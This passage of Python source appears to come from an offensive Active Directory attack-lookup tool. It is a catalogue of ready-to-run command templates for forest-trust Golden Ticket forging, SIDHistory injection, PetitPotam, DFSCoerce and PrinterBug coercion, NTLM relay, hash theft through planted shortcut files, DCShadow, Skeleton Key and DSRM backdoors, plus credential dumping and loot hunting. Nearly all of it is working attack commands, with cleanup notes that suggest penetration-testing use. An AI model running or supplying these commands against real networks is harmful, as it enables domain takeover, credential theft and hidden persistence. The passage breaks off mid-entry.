             "#       default for intra-forest ParentChild trusts -> the #1 real-world escalation.\n"
             "#       TRUE -> injected SIDs are stripped; the TrustKey ExtraSIDs chain will NOT work.\n"
             "#   - TGT Delegation (TGTDelegationEnabled): whether unconstrained-delegation TGTs cross\n"
             "#       the trust. Intra-forest it is effectively on; relevant for delegation-based pivots.\n"
             "#   - Transitivity: intra-forest trusts are transitive, so a child-of-child can reach the\n"
             "#       root by chaining one trust at a time."),
            ('go-to-trustkey', 'Exploitation: use the TrustKey attack (child -> parent, 3 methods)',
             "# This edge is a WRAPPER. The full exploitation chain (dump trust key -> forge inter-realm\n"
             "# ticket with ExtraSIDs -519 -> DCSync the parent) is in TrustKey:\n"
             "python3 adchain.py lookup TrustKey -s {attacker} -t {target} --target-type Domain "
             "-d {domain} --dc-ip {dc_ip} -p '{password}'"),
        ],
    },
    followup=[
        'SameForestTrust is informational -> jump to TrustKey for the actual child -> parent escalation.',
        'Confirm "Spoof SID History Blocked: FALSE" on the edge first; if FALSE, ExtraSIDs -519 works.',
    ],
    notes=[
        'This attack does not exploit anything itself - it decodes the BloodHound edge and points at TrustKey.',
        'Intra-forest (SameForestTrust/ParentChild): SID filtering is OFF by default -> ExtraSIDs escalation works. '
        'Inter-forest (ForestTrust): SID filtering is usually ON -> see the ForestTrust attack and expect -519 to be blocked.',
    ],
)

# v4.3.13 - SameForestTrust shows the FULL TrustKey exploitation chain inline (users expect
# every command in one lookup, not a "go see TrustKey" cross-reference). Keep SameForestTrust's
# own 'what-it-means' SID-filtering/TGT-delegation/transitivity explainer at the TOP, then splice
# in TrustKey's commands (STEP 0 -> METHOD A/B/C) after it. Only the commands are shared; the
# SameForestTrust where_to_find, description and notes (the BH-edge explanation) stay as-is.
ATTACKS['SameForestTrust']['commands'] = {
    'Domain': [ATTACKS['SameForestTrust']['commands']['Domain'][0]]  # keep 'what-it-means' first
              + list(ATTACKS['TrustKey']['commands']['Domain']),     # full child->parent chain inline
}

A('SIDHistory',
    severity='HIGH', category='Trusts',
    description='Inject SIDHistory for cross-forest / persistence.',
    where_to_find=['LDAP: sIDHistory with cross-domain SIDs.'],
    inputs_needed={'--extra': 'victim-user=<name>  extra-sid=<FOREIGN_SID>'},
    target_format={'User': 'sAMAccountName'},
    commands={
        'User': [
            ('bloodyAD', 'Linux (default Kali): write sIDHistory on the victim (needs DA / DCSync-level rights)',
             "# {t_sam} = victim you control; <EXTRA_SID> = privileged SID to inject (e.g. Domain Admins -512)\n"
             "# get the SID you want: nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(sAMAccountName=Administrator)' --attributes objectSid\n"
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add sidHistory {t_sam} <EXTRA_SID>"),
            ('mimikatz', 'ALT: Windows DA via Mimikatz DCShadow',
             INSTALL['mimikatz'] + "\n"
             "mimikatz.exe \"lsadump::dcshadow /object:<VICTIM_DN> /attribute:sIDHistory /value:<EXTRA_SID>\" exit"),
            ('verify', 'Verify the injected SID',
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(sAMAccountName={t_sam})' --attributes sIDHistory"),
            ('cleanup', 'CLEANUP: remove the sIDHistory you injected (this is persistence - revert it)',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} remove sidHistory {t_sam} <EXTRA_SID>\n"
             "# mimikatz path: clearing sIDHistory cleanly usually needs ntdsutil/PowerShell on the DC - document the change either way."),
        ],
    },
    followup=['Persistence; cross-forest escalation.'],
    notes=['SID filtering kills on new forest trusts; works on PARENT-CHILD.',
           'This is PERSISTENCE - it MUTATES the victim (sIDHistory). Document it and remove it (last Option).',
           'Prereq: Domain Admin or DCSync-equivalent rights to write sIDHistory.'],
)

A('ForestTrust',
    severity='CRITICAL', category='Trusts',
    description='Forge inter-forest TGT via ExtraSIDs (trust key + extra-sid 519).',
    where_to_find=['LDAP: trustedDomain with TRUST_TYPE_UPLEVEL.'],
    inputs_needed={'--extra': 'trust-key=<NT>  this-forest-sid=<SID>  other-forest-sid=<SID>'},
    target_format={'Domain': 'Not needed for the forge itself, but pass -t with YOUR forest-root DN '
                             '(e.g. DC=POSEIDON,DC=YZX), NOT the dotted FQDN. The OTHER forest is named inline in the commands.'},
    examples=[
        "python3 adchain.py lookup ForestTrust -s administrator -t 'DC=POSEIDON,DC=YZX' --target-type Domain -d POSEIDON.YZX --dc-ip 192.168.112.10 -p 'Pwned123!'",
    ],
    commands={
        'Domain': [
            ('setup', 'STEP 0: /etc/hosts + time sync (same as TrustKey)',
             "# Add BOTH forest-root DCs to /etc/hosts:\n"
             "# <YOUR_DC_IP>   yourdc.{domain}  {domain}  yourdc\n"
             "# {parent_dc_ip}  otherdc.{parent_domain}  {parent_domain}  otherdc\n"
             "sudo sh -c 'printf \"%s  %s\\n\" <YOUR_DC_IP> yourdc.{domain} >> /etc/hosts'\n"
             "sudo sh -c 'printf \"%s  %s\\n\" {parent_dc_ip} otherdc.{parent_domain} >> /etc/hosts'\n"
             "sudo ntpdate {dc_ip}"),
            ('get-sids', 'STEP 1: Get BOTH forest SIDs',
             "# YOUR forest SID:\n"
             "impacket-lookupsid '{domain}/{attacker}:{password}@{dc_ip}' 0 | grep -i 'Domain SID'   # -> {child_sid}\n"
             "# OTHER forest SID (point at their DC):\n"
             "impacket-lookupsid '{domain}/{attacker}:{password}@{parent_dc_ip}' 0 | grep -i 'Domain SID'   # -> {parent_sid}"),
            ('dump-trust', 'STEP 2: Dump the inter-forest trust key (the <OTHER_DOMAIN>$ account)',
             "impacket-secretsdump '{domain}/{attacker}:{password}@{dc_ip}' -just-dc-user '{parent_netbios}$'\n"
             "# Grab the AES256 key (preferred) and RC4/NT hash of the {parent_netbios}$ trust account"),
            ('forge-golden', 'STEP 3: Forge inter-forest Golden Ticket with ExtraSIDs (Enterprise Admins -519)',
             "impacket-ticketer -aesKey '{trust_key_aes}' -domain-sid '{child_sid}' -domain {domain} \\\n"
             "    -extra-sid '{parent_sid}-519' -spn krbtgt/{parent_domain} Administrator\n"
             "# RC4 fallback: -nthash '{trust_key_rc4}' instead of -aesKey\n"
             "# -extra-sid '{parent_sid}-519' = Enterprise Admins of the TARGET forest (they live in the forest root)\n"
             "export KRB5CCNAME=Administrator.ccache"),
            ('getST', 'STEP 4: Exchange referral for a service ticket in the other forest',
             "impacket-getST -k -no-pass -spn CIFS/{parent_dc_fqdn} -dc-ip {parent_dc_ip} \\\n"
             "    '{parent_domain}/Administrator'\n"
             "export KRB5CCNAME=Administrator.ccache"),
            ('shell', 'STEP 5: Shell / DCSync the other forest',
             "impacket-psexec  -k -no-pass {parent_dc_fqdn}\n"
             "impacket-wmiexec -k -no-pass {parent_dc_fqdn}\n"
             "impacket-secretsdump -k -no-pass '{parent_domain}/Administrator@{parent_dc_fqdn}' -just-dc"),
            ('pth', 'FOLLOW-UP: PtH with the other forest Administrator hash you just dumped',
             "impacket-wmiexec -hashes ':<OTHER_ADMIN_NT>' '{parent_domain}/Administrator@{parent_dc_fqdn}'"),
        ],
    },
    followup=[
        'Enterprise Admin across the entire other forest.',
        'If ExtraSIDs -519 is blocked by SID filtering (most external trusts): try -512 (Domain Admins) '
        'or check if SID History is enabled on the trust (BloodHound: "Spoof SID History Blocked: FALSE").',
    ],
    notes=['PREREQ: Domain Admin on YOUR forest (you dump the trust key first). Offline forge — no cleanup, but document it.',
           'SID Filtering on EXTERNAL trusts is usually ON (unlike intra-forest). -519 (Enterprise Admins) '
           'will be stripped. Only works if: (a) SID history is enabled on the trust, or (b) SID filtering is lax. '
           'If blocked, fall back to Kerberoast/NTLM relay across the trust instead of ExtraSIDs.',
           'Structure is identical to TrustKey but across FOREST boundaries instead of parent-child.'],
)


# -------------------- CATEGORY 10: Coercion / NTLM Relay --------------

A('PetitPotam',
    severity='HIGH', category='Coercion',
    description='Coerce DC/machine to authenticate to attacker via MS-EFSRPC.',
    where_to_find=['Any DC pre-2021 patch. Many 2022/2025 still vulnerable.'],
    inputs_needed={'--extra': 'listener=<KALI_FQDN or IP>'},
    target_format={'Computer': 'DC or target to coerce'},
    commands={
        'Computer': [
            ('relay-setup', 'TERMINAL 1 (start FIRST!) — pick your relay target before coercing',
             "# Pick ONE relay target and start ntlmrelayx BEFORE coercing:\n"
             "# A) RBCD write (SMB→LDAP): sudo impacket-ntlmrelayx -t ldaps://{dc_ip} --delegate-access --escalate-user {attacker} -smb2support\n"
             "# B) Shadow Creds (SMB→LDAPS): sudo impacket-ntlmrelayx -t ldaps://{dc_ip} --shadow-credentials --shadow-target '<TARGET$>' -smb2support\n"
             "# C) AD CS cert (HTTP→ADCS, ESC8): sudo impacket-ntlmrelayx -t http://<CA_FQDN>/certsrv/certfnsh.asp --adcs --template DomainController -smb2support\n"
             "# Then run the coerce command below in TERMINAL 2."),
            ('unauth', 'Try unauthenticated first',
             INSTALL['PetitPotam'] + "\n"
             "# <KALI_LISTENER> = your IP or a DNS name that resolves to you; {target} = machine to coerce\n"
             "python3 PetitPotam.py <KALI_LISTENER> {target}"),
            ('auth', 'With creds (more reliable)',
             "python3 PetitPotam.py -u {attacker} -p '{password}' -d {domain} <KALI_LISTENER> {target}"),
            ('nxc', 'ALT: nxc coerce_plus module (default Kali, no clone needed)',
             "nxc smb {target} -u {attacker} -p '{password}' -M coerce_plus -o LISTENER=<KALI_LISTENER>"),
        ],
    },
    followup=['Chain with ntlmrelayx (see NTLMRelay attack).'],
    notes=['Coercion mutates nothing - no cleanup. (If you added a DNS record for the listener, remove it: see AddDnsRecord.)',
           'Target coerces to the listener which must resolve - add a DNS record if using a name (see AddDnsRecord).',
           'MS-EFSRPC. If patched, try DFSCoerce / PrinterBug / Coercer.'],
)

A('DFSCoerce',
    severity='HIGH', category='Coercion',
    description='Coerce via MS-DFSNM (works when PetitPotam patched).',
    where_to_find=['Any DC with DFS service (default).'],
    inputs_needed={'--extra': 'listener=<KALI_FQDN>'},
    target_format={'Computer': 'DC to coerce'},
    commands={
        'Computer': [
            ('relay-setup', 'TERMINAL 1 (start FIRST!) — pick your relay target before coercing',
             "# Pick ONE relay target and start ntlmrelayx BEFORE coercing:\n"
             "# A) RBCD write (SMB→LDAP): sudo impacket-ntlmrelayx -t ldaps://{dc_ip} --delegate-access --escalate-user {attacker} -smb2support\n"
             "# B) Shadow Creds (SMB→LDAPS): sudo impacket-ntlmrelayx -t ldaps://{dc_ip} --shadow-credentials --shadow-target '<TARGET$>' -smb2support\n"
             "# C) AD CS cert (HTTP→ADCS, ESC8): sudo impacket-ntlmrelayx -t http://<CA_FQDN>/certsrv/certfnsh.asp --adcs --template DomainController -smb2support\n"
             "# Then run the coerce command below in TERMINAL 2."),
            ('coerce', 'Trigger (MS-DFSNM)',
             INSTALL['DFSCoerce'] + "\n"
             "# <KALI_LISTENER> = your IP/name that resolves to you; {target} = machine to coerce\n"
             "python3 dfscoerce.py -u {attacker} -p '{password}' -d {domain} <KALI_LISTENER> {target}"),
            ('nxc', 'ALT: nxc coerce_plus module (default Kali, tries DFSNM among others)',
             "nxc smb {target} -u {attacker} -p '{password}' -M coerce_plus -o LISTENER=<KALI_LISTENER> METHOD=DFSCoerce"),
        ],
    },
    followup=['Chain with ntlmrelayx.'],
    notes=['DFSCoerce often works where PetitPotam is patched. Coercion mutates nothing - no cleanup.'],
)

A('PrinterBug',
    severity='HIGH', category='Coercion',
    description='MS-RPRN SpoolSample - coerce via Print Spooler.',
    where_to_find=['Any machine with Print Spooler service running (nxc smb -M spooler).'],
    inputs_needed={'--extra': 'listener=<KALI_FQDN>'},
    target_format={'Computer': 'Target with Spooler running'},
    commands={
        'Computer': [
            ('relay-setup', 'TERMINAL 1 (start FIRST!) — pick your relay target before coercing',
             "# Pick ONE relay target and start ntlmrelayx BEFORE coercing:\n"
             "# A) RBCD write (SMB→LDAP): sudo impacket-ntlmrelayx -t ldaps://{dc_ip} --delegate-access --escalate-user {attacker} -smb2support\n"
             "# B) Shadow Creds (SMB→LDAPS): sudo impacket-ntlmrelayx -t ldaps://{dc_ip} --shadow-credentials --shadow-target '<TARGET$>' -smb2support\n"
             "# C) AD CS cert (HTTP→ADCS, ESC8): sudo impacket-ntlmrelayx -t http://<CA_FQDN>/certsrv/certfnsh.asp --adcs --template DomainController -smb2support\n"
             "# Then run the coerce command below in TERMINAL 2."),
            ('check-spooler', 'First confirm the Spooler is running on the target',
             "nxc smb {target} -u {attacker} -p '{password}' -M spooler"),
            ('printerbug', 'Trigger (MS-RPRN, printerbug.py ships in krbrelayx)',
             INSTALL['printerbug'] + "\n"
             "# <KALI_LISTENER> = your IP/name that resolves to you\n"
             "python3 printerbug.py '{domain}/{attacker}:{password}'@{target} <KALI_LISTENER>"),
            ('nxc', 'ALT: nxc coerce_plus module (default Kali)',
             "nxc smb {target} -u {attacker} -p '{password}' -M coerce_plus -o LISTENER=<KALI_LISTENER> METHOD=PrinterBug"),
            ('spoolsample-rubeus', 'ALT: Windows foothold',
             INSTALL['SpoolSample'] + "\n"
             "SpoolSample.exe <TARGET> <KALI_LISTENER>"),
        ],
    },
    followup=['Chain with ntlmrelayx or Rubeus monitor (unconstrained delegation path).'],
    notes=['Spooler disabled on many 2022+ servers - check first (-M spooler). Coercion mutates nothing - no cleanup.'],
)

A('Coercer',
    severity='HIGH', category='Coercion',
    description='Universal coercer - tries all known coerce methods.',
    where_to_find=['Install: pipx install coercer.'],
    inputs_needed={'--extra': 'listener=<KALI_FQDN>'},
    target_format={'Computer': 'Target'},
    commands={
        'Computer': [
            ('relay-setup', 'TERMINAL 1 (start FIRST!) — pick your relay target before coercing',
             "# Pick ONE relay target and start ntlmrelayx BEFORE coercing:\n"
             "# A) RBCD write (SMB→LDAP): sudo impacket-ntlmrelayx -t ldaps://{dc_ip} --delegate-access --escalate-user {attacker} -smb2support\n"
             "# B) Shadow Creds (SMB→LDAPS): sudo impacket-ntlmrelayx -t ldaps://{dc_ip} --shadow-credentials --shadow-target '<TARGET$>' -smb2support\n"
             "# C) AD CS cert (HTTP→ADCS, ESC8): sudo impacket-ntlmrelayx -t http://<CA_FQDN>/certsrv/certfnsh.asp --adcs --template DomainController -smb2support\n"
             "# Then run the coerce command below in TERMINAL 2."),
            ('analyze', 'Which methods work on target',
             INSTALL['Coercer'] + "\n"
             "coercer analyze -u {attacker} -p '{password}' -d {domain} -t {target}"),
            ('coerce-all', 'Fire all methods',
             "coercer coerce -u {attacker} -p '{password}' -d {domain} -t {target} -l <KALI_LISTENER>"),
            ('coerce-filtered', 'Filter transport',
             "coercer coerce -u {attacker} -p '{password}' -d {domain} -t {target} -l <KALI_LISTENER> --filter-transport http"),
            ('nxc', 'ALT: nxc coerce_plus module (default Kali, no pipx install)',
             "nxc smb {target} -u {attacker} -p '{password}' -M coerce_plus -o LISTENER=<KALI_LISTENER>"),
        ],
    },
    followup=['Chain with ntlmrelayx.'],
    notes=['Covers MS-EFSR, MS-DFSNM, MS-RPRN, MS-FSRVP, and more. Coercion mutates nothing - no cleanup.'],
)

A('NTLMTheft',
    severity='HIGH', category='Coercion',
    description='You have WRITE on a share that users/services browse. Plant a file whose '
                'icon/path points at a UNC on YOUR host -> Windows auto-authenticates -> you '
                'capture the NetNTLMv2 and crack it. No creds needed to start (even guest write works).',
    where_to_find=['nxc smb <HOST> -u <user> -p <pass> --shares  -> a share showing WRITE.',
                   'A README/hint saying files are "collected/processed" = something browses the share.'],
    inputs_needed={'--extra': 'share=<WRITABLE_SHARE>  listener_ip=<YOUR_TUN0_IP>'},
    target_format={'any': 'The host serving the writable share (e.g. WS-IT.orion.local)'},
    commands={
        'any': [
            ('see-modules', 'List nxc file-theft modules',
             "nxc smb -L | grep -iE 'slinky|drop-sc|spider'"),
            ('plant-slinky', 'Plant a .lnk whose icon triggers SMB auth to you (persistent on the share)',
             "nxc smb {target_fqdn} -u '{attacker}' -p '{password}' -M slinky "
             "-o SERVER=<YOUR_TUN0_IP> NAME=ticket-0a137 SHARES=<WRITABLE_SHARE>"),
            ('plant-dropsc', 'ALTERNATIVE: drop-sc module (.url / .scf style theft)',
             "nxc smb {target_fqdn} -u '{attacker}' -p '{password}' -M drop-sc "
             "-o SERVER=<YOUR_TUN0_IP> FILENAME=ticket SHARE=<WRITABLE_SHARE>"),
            ('capture-listener', 'Capture the incoming auth (clean listener, no LLMNR/NBT-NS poisoning)',
             "sudo impacket-smbserver share ./loot -smb2support\n"
             "# ALTERNATIVE capture tool: sudo responder -I tun0   (the .lnk is a direct UNC, "
             "so capture works without enabling Responder's poisoners)"),
            ('crack', 'Crack the captured NetNTLMv2 hash',
             "hashcat -m 5600 captured.hash /usr/share/wordlists/rockyou.txt"),
            ('cleanup', 'Remove the planted file when done',
             "# nxc smb {target_fqdn} -u '{attacker}' -p '{password}' -M slinky "
             "-o SERVER=<YOUR_TUN0_IP> NAME=ticket-0a137 SHARES=<WRITABLE_SHARE> CLEANUP=True"),
        ],
    },
    followup=['Cracked -> you now have that user\'s PASSWORD (not just a hash) -> see NEXT STEPS.'],
    notes=['hashcat -m 5600 = NetNTLMv2 (what SMB/.lnk theft yields). -m 5500 = NetNTLMv1 (rare).',
           'If the hash will not crack, RELAY it live instead (see NTLMRelay) rather than cracking.',
           'This is the classic writable-share foothold: guest/anon write on an Uploads share.'],
)

A('NTLMRelay',
    severity='CRITICAL', category='NTLM relay',
    description='Capture NTLM auth and relay to a target service.',
    where_to_find=['Any coerce + a target with weak signing.'],
    inputs_needed={'--extra': 'relay-to=ldap|ldaps|smb|http  target-host=<FQDN>  attack=delegate|dcsync|shadow'},
    target_format={'Computer': 'Relay target.'},
    commands={
        'Computer': [
            ('check-signing', 'Check SMB/LDAP signing',
             "nxc smb {dc_ip} --gen-relay-list /tmp/relay.txt\nnxc ldap {dc_ip} -u {attacker} -p '{password}'  # look for signing:None"),
            ('relay-ldap-rbcd', 'SMB->LDAP, write RBCD on target',
             "sudo impacket-ntlmrelayx -t ldap://{dc_ip} --delegate-access --escalate-user {attacker} -smb2support"),
            ('relay-ldaps', 'SMB->LDAPS (needs --remove-mic if signing enforced on SMB)',
             "sudo impacket-ntlmrelayx -t ldaps://{dc_ip} --delegate-access --escalate-user {attacker} -smb2support --remove-mic"),
            ('relay-ldaps-ssl-fix', 'If SSL errors: OpenSSL legacy config',
             "cat > /tmp/sslcfg << EOF\nopenssl_conf = default_conf\n[default_conf]\nssl_conf = ssl_sect\n[ssl_sect]\nsystem_default = system_default_sect\n[system_default_sect]\nMinProtocol = TLSv1\nCipherString = DEFAULT:@SECLEVEL=0\nEOF\n"
             "sudo OPENSSL_CONF=/tmp/sslcfg impacket-ntlmrelayx -t ldaps://{dc_ip} --delegate-access --escalate-user {attacker} -smb2support --remove-mic"),
            ('relay-shadowcred', 'SMB->LDAPS, write Shadow Credentials',
             "sudo impacket-ntlmrelayx -t ldaps://{dc_ip} --shadow-credentials --shadow-target '<TARGET$>' -smb2support"),
            ('relay-adcs', 'HTTP coerce -> AD CS web (ESC8)',
             "sudo impacket-ntlmrelayx -t http://<CA_FQDN>/certsrv/certfnsh.asp --adcs --template DomainController -smb2support"),
            ('coerce-dc', 'FROM: coerce DC via PetitPotam',
             "python3 PetitPotam.py -u {attacker} -p '{password}' -d {domain} <KALI_LISTENER> {dc_ip}"),
            ('after-rbcd-getST', 'POST: impersonate Admin via RBCD',
             "impacket-getST -spn 'cifs/<TARGET_FQDN>' -impersonate Administrator '{domain}/{attacker}:{password}' -dc-ip {dc_ip}"),
        ],
    },
    followup=[
        'RBCD set -> getST -> wmiexec -k.',
        'Shadow Creds set -> gettgtpkinit -> wmiexec -k.',
        'AD CS cert -> certipy-ad auth -> PtH.',
    ],
    notes=[
        'RELAY RULE: you can only relay to a target that does NOT enforce signing/channel-binding for that protocol. '
        'SMB signing required -> SMB relay blocked. LDAP signing+CB enforced -> LDAP/LDAPS relay blocked. '
        'Check first (check-signing Option); a DC that enforces SMB signing is a dead relay target for SMB.',
        'DC SMB signing REQUIRED by default on 2025. LDAP signing often None (so SMB->LDAP RBCD still works).',
        'You cannot relay auth back to the SAME host it came from (MS08-068 / cross-protocol mitigations).',
        'For LDAPS SSL "Connection reset by peer": OpenSSL legacy config (see relay-ldaps-ssl-fix).',
        'ESC8 (relay HTTP->LDAP) is often simplest if AD CS web enabled. Coercion mutates nothing; '
        'if you added a DNS record for the listener, remove it (see AddDnsRecord).',
    ],
)

A('AddDnsRecord',
    severity='MEDIUM', category='DNS abuse',
    description='Create DNS record for your Kali -> coercion listener name resolves.',
    where_to_find=['LDAP: ADIDNS zones under CN=MicrosoftDNS. ANY authenticated user has CREATE_CHILD by default on CN=MicrosoftDNS.'],
    inputs_needed={
        '--extra': 'record-name=<name>  record-ip=<kali-ip>',
    },
    target_format={'Domain': 'Not needed - targets DNS zones.'},
    commands={
        'any': [
            ('add-sern', 'Add A record in main zone (dnstool.py ships in krbrelayx)',
             INSTALL['krbrelayx'] + "\n"
             "cd /tmp/krbrelayx && python3 dnstool.py -u '{domain}\\{attacker}' -p '{password}' -r <RECORD_NAME> -d <KALI_IP> -a add --zone {domain} {dc_ip}"),
            ('add-msdcs-fallback', 'If main zone denied, _msdcs with --forest flag',
             "cd /tmp/krbrelayx && python3 dnstool.py -u '{domain}\\{attacker}' -p '{password}' --forest -r <RECORD_NAME> -d <KALI_IP> -a add --zone _msdcs.{domain} {dc_ip}"),
            ('verify', 'Verify resolution (may take 2-3 min)',
             "dig @{dc_ip} <RECORD_NAME>.{domain}\ndig @{dc_ip} <RECORD_NAME>._msdcs.{domain}"),
            ('remove', 'Cleanup',
             "python3 dnstool.py -u '{domain}\\{attacker}' -p '{password}' -r <RECORD_NAME> -a remove --zone {domain} {dc_ip}"),
        ],
    },
    followup=['Now coerce DC to <RECORD>.{domain} -> relay or Unconstrained TGT capture.'],
    notes=['DNS propagation 1-3 minutes. If NXDOMAIN after 5 min, try --forest for _msdcs zone.'],
)


# -------------------- CATEGORY 11: Advanced / Persistence -------------

A('DCShadow',
    severity='CRITICAL', category='Persistence',
    description='Register fake DC and push updates. Powerful but noisy.',
    where_to_find=['Prereq: DA or SYSTEM on member server.'],
    inputs_needed={'--extra': 'victim-user=<name>  attribute=<attr>  value=<v>'},
    target_format={'User': 'Victim to modify'},
    commands={
        'User': [
            ('mimikatz', 'Run as DA/SYSTEM (Windows foothold required)',
             INSTALL['mimikatz'] + "\n"
             "# RECORD the victim's original primaryGroupID first (usually 513 Domain Users):\n"
             "# nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(sAMAccountName=<VICTIM>)' --attributes primaryGroupID\n"
             "mimikatz.exe \"lsadump::dcshadow /object:<VICTIM_DN> /attribute:primaryGroupID /value:512\" exit"),
            ('verify', 'Victim is now in Domain Admins (primaryGroupID=512)',
             "nxc ldap {dc_ip} -u <VICTIM> -p '<PASS>' --groups"),
            ('cleanup', 'CLEANUP: revert the attribute you pushed (restore original primaryGroupID)',
             "mimikatz.exe \"lsadump::dcshadow /object:<VICTIM_DN> /attribute:primaryGroupID /value:513\" exit\n"
             "# ALT (default Kali): bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} set object <VICTIM> primaryGroupID -v 513"),
        ],
    },
    followup=['Victim is now DA.'],
    notes=['Needs 2 processes: push + listener. Mimikatz handles both. Prereq: DA or SYSTEM on a member server.',
           'MUTATES the victim via a rogue replication push - record the original value and revert (last Option). Noisy: logs to the DC.'],
)

A('SkeletonKey',
    severity='CRITICAL', category='Persistence',
    description='Patch LSASS on DC so any user auth works with master pass "mimikatz".',
    where_to_find=['Prereq: SYSTEM on DC.'],
    inputs_needed={'standard': 'DA.'},
    target_format={'Computer': 'DC'},
    commands={
        'Computer': [
            ('mimikatz', 'Deploy on the DC (survives until DC reboot) - needs SYSTEM on the DC',
             INSTALL['mimikatz'] + "\n"
             "mimikatz.exe \"privilege::debug\" \"misc::skeleton\" exit"),
            ('use', 'Login as anyone with master password "mimikatz" (real pw still works too)',
             "evil-winrm -i <DC_IP> -u Administrator -p 'mimikatz'"),
            ('cleanup', 'CLEANUP: the patch lives in LSASS memory only - reboot the DC removes it',
             "# There is no on-disk change. To remove before a reboot you must restart the DC (or LSASS).\n"
             "# Document that the DC LSASS was patched and needs a reboot to be fully clean."),
        ],
    },
    followup=['Persistence until reboot.'],
    notes=['Prereq: SYSTEM/admin ON the DC (deployed in LSASS memory). NOISY and reset on reboot. Not persistent.',
           'Patches LSASS in memory (no disk change) - only a DC reboot/LSASS restart clears it. Document it.'],
)

A('DSRM',
    severity='HIGH', category='Persistence',
    description='Enable DSRM login over network -> local admin on DC with DSRM password.',
    where_to_find=['Prereq: DA.'],
    inputs_needed={'standard': 'DA.'},
    target_format={'Computer': 'DC'},
    commands={
        'Computer': [
            ('dump-dsrm', 'Dump DSRM hash via secretsdump',
             "impacket-secretsdump '{domain}/{attacker}:{password}@{dc_ip}' -just-dc -user-status | grep -i DSRM"),
            ('enable-logon', 'Enable network DSRM login (MUTATES the DC registry - record the old value first)',
             "# record current value so you can restore it (often the key is ABSENT = default behavior 0):\n"
             "reg query 'HKLM\\System\\CurrentControlSet\\Control\\Lsa' /v DsrmAdminLogonBehavior\n"
             "reg add 'HKLM\\System\\CurrentControlSet\\Control\\Lsa' /v DsrmAdminLogonBehavior /t REG_DWORD /d 2 /f"),
            ('pth-dsrm', 'PtH as DSRM admin (local-account auth)',
             "impacket-wmiexec -hashes ':<DSRM_HASH>' Administrator@{dc_ip}"),
            ('cleanup', 'CLEANUP: revert the DsrmAdminLogonBehavior registry change on the DC',
             "# if the key did not exist before, DELETE it; if it had a value, set it back:\n"
             "reg delete 'HKLM\\System\\CurrentControlSet\\Control\\Lsa' /v DsrmAdminLogonBehavior /f\n"
             "# OR restore the prior value: reg add ... /v DsrmAdminLogonBehavior /t REG_DWORD /d <OLD_VALUE> /f"),
        ],
    },
    followup=['Backdoor access to DC.'],
    notes=['DSRM = Directory Services Restore Mode. Local admin of DC in disaster recovery.',
           'Prereq: Domain Admin / admin on the DC (you dump the DSRM hash via DCSync and edit the DC registry).',
           'MUTATES the DC registry (DsrmAdminLogonBehavior) - record the old state and revert (last Option).'],
)

A('AdminTo',
    severity='HIGH', category='Lateral movement',
    description='BloodHound "AdminTo" edge — you are local admin on target. No exploit needed: just log in and dump.',
    where_to_find=[
        'BloodHound: "AdminTo" edge from your Owned user to a Computer node.',
        'Confirm: nxc smb <HOST> -u <you> -p <pass>  -> "(Pwn3d!)" means local admin.',
    ],
    inputs_needed={
        '-t': 'Computer sAMAccountName (target host).',
        '--target-type': 'Computer.',
    },
    target_format={'Computer': COMPUTER_TARGET_FORMAT},
    commands={
        'Computer': [
            ('confirm', 'Confirm local admin',
             "nxc smb {target_fqdn} -u {attacker} -p '{password}'  # look for (Pwn3d!)"),
            ('shell-winrm', 'Shell via WinRM (port 5985)',
             "evil-winrm -i {target_fqdn} -u {attacker} -p '{password}'"),
            ('shell-wmiexec', 'ALT: Shell via WMI (no WinRM needed)',
             "impacket-wmiexec '{domain}/{attacker}:{password}'@{target_fqdn}"),
            ('shell-psexec', 'ALT: Shell via PsExec (port 445, noisy)',
             "impacket-psexec '{domain}/{attacker}:{password}'@{target_fqdn}"),
            ('shell-smbexec', 'ALT: Shell via SMBExec (port 445, stealthier)',
             "impacket-smbexec '{domain}/{attacker}:{password}'@{target_fqdn}"),
            ('dump-sam', 'Dump local SAM + LSA secrets + cached creds',
             "impacket-secretsdump '{domain}/{attacker}:{password}'@{target_fqdn} -outputfile /tmp/{t_sam}_dump"),
            ('dump-vss', 'ALT: Dump via VSS (if DRSUAPI blocked)',
             "impacket-secretsdump '{domain}/{attacker}:{password}'@{target_fqdn} -use-vss"),
            ('loot', 'Hunt for creds on disk (PSReadLine history, unattend.xml, wifi profiles)',
             "# In evil-winrm session:\n"
             "type C:\\Users\\*\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt\n"
             "type C:\\Windows\\Panther\\unattend.xml\n"
             "netsh wlan show profile * key=clear"),
        ],
    },
    followup=[
        'SAM dump -> local admin hash -> spray to other hosts.',
        'LSA secrets -> machine account hash, service account creds, DPAPI keys.',
        'If this is a DC -> secretsdump with -just-dc gives ALL domain hashes (DCSync equivalent).',
    ],
    notes=['AdminTo is not an exploit — it means you ALREADY have admin. Just log in and dump.',
           'WinRM (5985) is quieter than PsExec (445). Check port: nxc winrm <HOST> -u <you> -p <pass>.',
           'On a DC: local admin = can dump NTDS via -just-dc or reg save + secretsdump.'],
)

A('CanRDP',
    severity='MEDIUM', category='Lateral movement',
    description='BloodHound "CanRDP" edge — your user can RDP to the target (member of Remote Desktop Users).',
    where_to_find=[
        'BloodHound: "CanRDP" edge from your Owned user/group to a Computer node.',
        'Confirm: nxc rdp <HOST> -u <you> -p <pass>  -> check for "SHELL_ACCESS".',
    ],
    inputs_needed={
        '-t': 'Computer sAMAccountName (target host).',
        '--target-type': 'Computer.',
    },
    target_format={'Computer': COMPUTER_TARGET_FORMAT},
    commands={
        'Computer': [
            ('confirm', 'Confirm RDP access',
             "nxc rdp {target_fqdn} -u {attacker} -p '{password}'"),
            ('rdp-xfreerdp', 'RDP via xfreerdp (default Kali)',
             "xfreerdp /v:{target_fqdn} /u:{attacker} /p:'{password}' /d:{domain} /cert-ignore /dynamic-resolution"),
            ('rdp-rdesktop', 'ALT: rdesktop (default Kali)',
             "rdesktop -u {attacker} -p '{password}' -d {domain} {target_fqdn}"),
            ('rdp-pth', 'RDP with NT hash (Restricted Admin must be enabled on target)',
             "xfreerdp /v:{target_fqdn} /u:{attacker} /pth:<NT_HASH> /d:{domain} /cert-ignore\n"
